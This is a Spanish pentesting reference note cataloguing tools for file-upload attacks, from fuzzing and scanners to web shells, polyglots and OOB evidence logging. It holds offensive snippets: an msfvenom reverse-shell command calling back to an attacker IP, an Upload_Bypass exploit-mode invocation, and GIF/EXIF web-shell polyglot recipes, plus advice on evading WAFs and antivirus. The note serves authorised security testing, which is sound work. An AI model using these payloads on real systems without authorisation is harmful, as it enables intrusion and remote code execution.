---
tags:
  - Web/Red-Team
  - Pentesting/Enumeracion
  - Pentesting/Explotacion
  - File-Upload
  - Tipo/Arsenal
Descripción: "Qué herramienta se usa en cada fase del upload y cuál está viva de verdad, con la fecha de último push en vez de un adjetivo"
Fecha de actualización: 2026-12-29
Nota previa: "[[14 - Prevención de File Upload Attacks]]"
Nota siguiente: "[[16 - Playbook de File Upload]]"
Area: "[[File Upload.base|File Upload]]"
---

El resto del sub-tema enseña la vulnerabilidad a bajo nivel —imprescindible para reconocerla y exprimirla—. Esta nota es el complemento operativo: el set de herramientas que se usa hoy en un engagement real, organizado por las cuatro fases del trabajo (**detección, evasión, explotación, registro**). Todos los estados de mantenimiento llevan su fecha de último push, verificada contra la API de GitHub el **2026-12-15**, porque <mark style="background: #FFB8EBA6;">en este sub-tema abundan tanto las herramientas abandonadas que se siguen recomendando como las vivas que se dan por muertas</mark>.

# 1. Mapeo y detección

| Herramienta | Rol | Estado |
| - | - | - |
| **Burp Suite Pro** / **Caido** | Proxy, `Repeater`, `Intruder`. Núcleo del trabajo manual ([[02 - Interceptación de peticiones\|interceptar y replay]]) | Comercial, en desarrollo |
| **ffuf** | Fuzzing de extensiones, Content-Types y magic bytes | v2.3.0 |
| **nuclei** | Escaneo masivo de endpoints y CVEs de upload en bug bounty | Motor v3.11.1 · templates v10.5.4 (2026-12-04) |
| **katana** + **gau** + **LinkFinder** | Descubrir endpoints de subida ocultos en el JavaScript (y `.js.map`) | `katana` 2026-12-15 · `gau` 2026-10-12 |
| **interactsh** / **Burp Collaborator** | Canal OOB para confirmar [[12 - Detección y metodología en entornos reales\|upload ciego]] | 2026-12-13 |

```shell-session
$ ffuf -request upload.req -request-proto https -w web-extensions.txt:EXT -fr "not allowed" -mc 200
$ nuclei -l hosts.txt -tags file-upload,unrestricted-upload -severity high,critical
```

# 2. Scanners de upload dedicados

| Herramienta | Qué hace | Estado (jun-2026) |
| - | - | - |
| **[Upload Scanner](https://github.com/modzero/mod0BurpUploadScanner)** (modzero, Burp Pro) | Muta el upload con 25+ módulos: EXIF, SVG/TIFF/PDF XXE, ImageTragick, Ghostscript, polyglots; `ReDownloader` verifica supervivencia | <mark style="background: #FFB8EBA6;">**Archivado** por su autor; último push 2023-12-25</mark>. Sigue siendo el más completo contra procesadores legacy, que es justo lo que no cambia |
| **[Upload_Bypass](https://github.com/sAjibuu/Upload_Bypass)** (sAjibuu) | Automatiza bypasses por módulos; 3 modos: detección, explotación (web shell UUID), anti-malware (EICAR) | Último push y última release (`v3.0.9#dev`) el **2024-07-22**: funcional pero estancado. <mark style="background: #FF5582A6;">Prohibido en el OSCP</mark> |
| **[fuxploider](https://github.com/almandin/fuxploider)** | Enumera qué extensiones/MIME acepta el server | <mark style="background: #FF5582A6;">**No está abandonado**: último push 2025-05-08</mark> (la fecha de 2018 que repiten las guías es falsa). Sigue siendo lo más rápido para enumerar qué acepta el servidor |

```shell-session
$ python upload_bypass.py -r request.txt -s 'successfully uploaded' -E php -D /uploads \
    -i extension_shuffle,double_extension,svg_xxe --exploit --burp_http
```

> [!important]+ A mano primero, herramienta afinada después
> <mark style="background: #8000E1A6;">Detecta y confirma el contexto manualmente; lanza el scanner afinado al punto exacto.</mark> Igual que con [[01 - Detección de SQL Injection|SQLMap en SQLi]] o [[10 - Arsenal de herramientas para Command Injection|commix]], las herramientas automáticas fallan en contextos raros (JSON anidado, presigned URLs, second-order) y generan mucho ruido. Un scanner a ciegas contra todo dispara WAFs y *rate limits* y quema el objetivo.

# 3. Generación de payloads

**Web shells** (elige según el AV y el SO):

| Shell | Cuándo | Estado |
| - | - | - |
| **[weevely3](https://github.com/epinna/weevely3)** | PHP **ofuscado**, comunicación encubierta; evade firmas y trae 30+ módulos | Push 2025-10-01 · v4.0.3 |
| **[p0wny-shell](https://github.com/flozz/p0wny-shell)** | PHP de un fichero, *fallbacks* de ejecución → funciona con `disable_functions` parcial | Push 2025-08-11 |
| **[phpbash](https://github.com/Arrexel/phpbash)** | Terminal en navegador, requiere `shell_exec` | <mark style="background: #FFB8EBA6;">No está archivado</mark>, pero sin un push desde 2018-02-14. Funcional porque es un único fichero PHP |
| **[Antak](https://github.com/samratashok/nishang)** (Nishang) | Web shell ASPX para IIS/.NET (ejecuta PowerShell) | Funcional (2017) |

**Reverse shells**: `msfvenom` y **[revshells.com](https://www.revshells.com/)** (generador interactivo, listo para pegar).

```shell-session
$ msfvenom -p php/reverse_php LHOST=10.10.14.5 LPORT=4444 -f raw -o shell.php
```

> [!warning]+ Gotcha de payload
> `php/meterpreter/reverse_tcp` empieza con `/*<?php` y algunos WAF lo bloquean por ese patrón; <mark style="background: #FFB86CA6;">`php/reverse_php` es más compacto y silencioso</mark>. Con `disable_functions` restrictivo, ni msfvenom ni el web shell clásico bastan: hay que escalar (p. ej. `chankro`).

**Metadatos e imagen**:

- **[exiftool](https://exiftool.org)**: inyecta PHP/XSS en metadatos de una imagen válida. No es solo un truco —`CVE-2021-22204` (RCE en ExifTool vía DjVu); su explotación en GitLab se rastreó como `CVE-2021-22205` y ganó [$19.000 en HackerOne](https://hackerone.com/reports/1154542)— porque el *pipeline* procesa el fichero por contenido, ignorando la extensión.
- **ImageMagick** (`convert`): PoC de `CVE-2022-44268` (lectura de ficheros vía chunk `tEXt`), payloads MVG de ImageTragick.
- **[oxml_xxe](https://github.com/BuffaloWill/oxml_xxe)**: inyecta XXE en DOCX/XLSX/PPTX/ODT. **[malicious-pdf](https://github.com/jonaslejon/malicious-pdf)**: 67 PDFs para OOB/SSRF/XXE (push 2026-11-27, de lo más vivo del arsenal).

**Polyglots**:

| Polyglot | Construcción | Nota |
| - | - | - |
| GIF89a+PHP | `echo 'GIF89a<?php ... ?>' > shell.php` | El más simple |
| JPEG+PHP (EXIF) | `exiftool -Comment='<?php ... ?>' real.jpg` | Portable (trigger = extensión) |
| PHAR+JPEG | `phpggc --phar-jpeg` | Vía `phar://` → deserialización |
| **PNG IDAT** | [PNG-IDAT-Payload-Generator](https://github.com/huntergregal/PNG-IDAT-Payload-Generator) | <mark style="background: #FF5582A6;">Único que sobrevive a un *resize* GD/ImageMagick</mark> |

# 4. Registro y evidencia

<mark style="background: #ADCCFFA6;">Una PoC reproducible vale más que el hallazgo</mark>:

- **interactsh** (`-o logs.txt -sf session.json`): sus logs DNS/HTTP son la **evidencia limpia** de un [[12 - Detección y metodología en entornos reales|upload ciego]] (SSRF/XXE/RCE OOB) para el informe.
- **Historial de Burp / Caido**: la petición de upload + respuesta con la ruta es la fuente de verdad del engagement.
- **Burp Collaborator**: captura la request completa que envió el server, no solo el callback.

# 5. Las superficies que el arsenal clásico no cubre

Las herramientas de arriba asumen el modelo de 2015: un `<form>` que sube a un script del servidor. <mark style="background: #FF5582A6;">Tres superficies modernas no tienen escáner y se prueban a mano</mark>, y son precisamente donde hoy están los hallazgos:

| Superficie | Cómo se prueba | Nota del detalle |
| - | - | - |
| **Subida directa a almacenamiento** (presigned, POST policy, SAS, tus) | Interceptar la llamada que *pide* la URL firmada y manipular lo que no está firmado: `key`, `Content-Type`, cabeceras no listadas en `X-Amz-SignedHeaders` | [[11 - Subida directa a almacenamiento - presigned, POST policy, SAS y tus\|nota 11]] |
| **El fichero una vez servido** | Comprobar `Content-Type`, `Content-Disposition`, `X-Content-Type-Options` y el **origen** desde el que se sirve; registrar un Service Worker si el `.js` cae en el mismo origen | [[10 - El fichero servido - sniffing, Content-Disposition y Service Workers\|nota 10]] |
| **Procesadores de la cadena** (ImageMagick, Ghostscript, LibreOffice, PDF.js) | Identificar la librería y su versión por su huella de salida, y probar el PoC del CVE que le toque | [[07 - Procesamiento server-side - ImageMagick, Ghostscript y Upload2Shell\|nota 07]] |

En las tres, la herramienta útil no es un escáner sino **el proxy más un oráculo OOB**: `interactsh` para ver si el servidor sale a la red, y el `Repeater` para manipular un campo cada vez. <mark style="background: #8000E1A6;">Un escáner de upload no entiende una política POST de S3 ni un `Upload-Metadata` de tus</mark>, así que no va a encontrarlo por ti.

```shell-session
# ¿Qué campos van firmados? Compara la política decodificada con lo que envía el formulario
$ echo '<valor del campo policy>' | base64 -d | jq .

# ¿El fichero se sirve en el origen principal o en uno aislado?
$ curl -sI "https://target/uploads/x.html" | grep -iE 'content-type|content-disposition|x-content-type'
```

# Flujo de referencia

```text
Mapear superficie (Burp/Caido + JS: katana/gau/LinkFinder, presigned S3)
   → Fuzz de extensión/Content-Type (ffuf + SecLists) · barrido (nuclei)
   → Huella del validador (mensaje de error) + oráculo OOB (interactsh) si es ciego
   → Payload acorde al contexto (web shell / polyglot / SVG / exploit de librería / contenedor)
   → ¿WAF/AV? evasión (Upload_Bypass, weevely, EICAR de prueba)
   → ¿Subida directa a S3/Azure? manipula lo NO firmado, no el fichero
   → ¿Dónde y cómo se sirve? Content-Type, Content-Disposition, origen
   → Registrar (historial Burp/Caido + logs interactsh → informe)
```

> [!warning]+ OPSEC, rate limiting y recodificación
> Las herramientas automáticas son ruidosas: en un programa con WAF, un scanner a saco gana un baneo de IP. Empieza suave y respeta el *scope*. Y recuerda: <mark style="background: #FFB8EBA6;">si el server recodifica la imagen (Cloudflare Images, AWS `sharp`), los polyglots mueren</mark> salvo el del chunk IDAT —confirma primero si se sirve el fichero original.

> [!info]+ Fuentes y repos
> - [Upload_Bypass](https://github.com/sAjibuu/Upload_Bypass) · [Upload Scanner (modzero)](https://github.com/modzero/mod0BurpUploadScanner) · [fuxploider](https://github.com/almandin/fuxploider)
> - [weevely3](https://github.com/epinna/weevely3) · [p0wny-shell](https://github.com/flozz/p0wny-shell) · [revshells.com](https://www.revshells.com/)
> - [exiftool](https://exiftool.org) · [oxml_xxe](https://github.com/BuffaloWill/oxml_xxe) · [malicious-pdf](https://github.com/jonaslejon/malicious-pdf) · [PNG-IDAT generator](https://github.com/huntergregal/PNG-IDAT-Payload-Generator)
> - [PayloadsAllTheThings — Upload Insecure Files](https://swisskyrepo.github.io/PayloadsAllTheThings/Upload%20Insecure%20Files/) · [HackTricks — File Upload](https://book.hacktricks.xyz/pentesting-web/file-upload)

Con esto se cierra el sub-tema. El recorrido completo: [[00 - Introducción a los File Upload Attacks|qué es]] y la [[01 - Explotación básica - web shells y reverse shells|explotación básica]]; el bloque de bypass de filtros ([[02 - Bypass de validación en cliente|cliente]], [[03 - Bypass de blacklist de extensiones|blacklist]], [[04 - Bypass de whitelist y doble extensión|whitelist]], [[05 - Validación de tipo - Content-Type y magic bytes|tipo]]); los [[06 - Uploads limitados - SVG, polyglots y metadatos|uploads limitados]]; y las cinco superficies modernas — [[07 - Procesamiento server-side - ImageMagick, Ghostscript y Upload2Shell|procesamiento server-side]], [[08 - Archivos comprimidos y documentos - ZIP Slip, symlinks y XXE en OOXML|contenedores]], [[09 - Nombre de fichero y race conditions|nombre y carreras]], [[10 - El fichero servido - sniffing, Content-Disposition y Service Workers|el fichero servido]] y [[11 - Subida directa a almacenamiento - presigned, POST policy, SAS y tus|subida directa]]. Cierran la [[12 - Detección y metodología en entornos reales|metodología]], la [[13 - Telemetría y evasión - antivirus, EDR y disable_functions|telemetría y evasión]], la [[14 - Prevención de File Upload Attacks|prevención]] y este arsenal.

> [!info]+ El procedimiento completo
> El orden de uso y el criterio de elección: [[16 - Playbook de File Upload]].
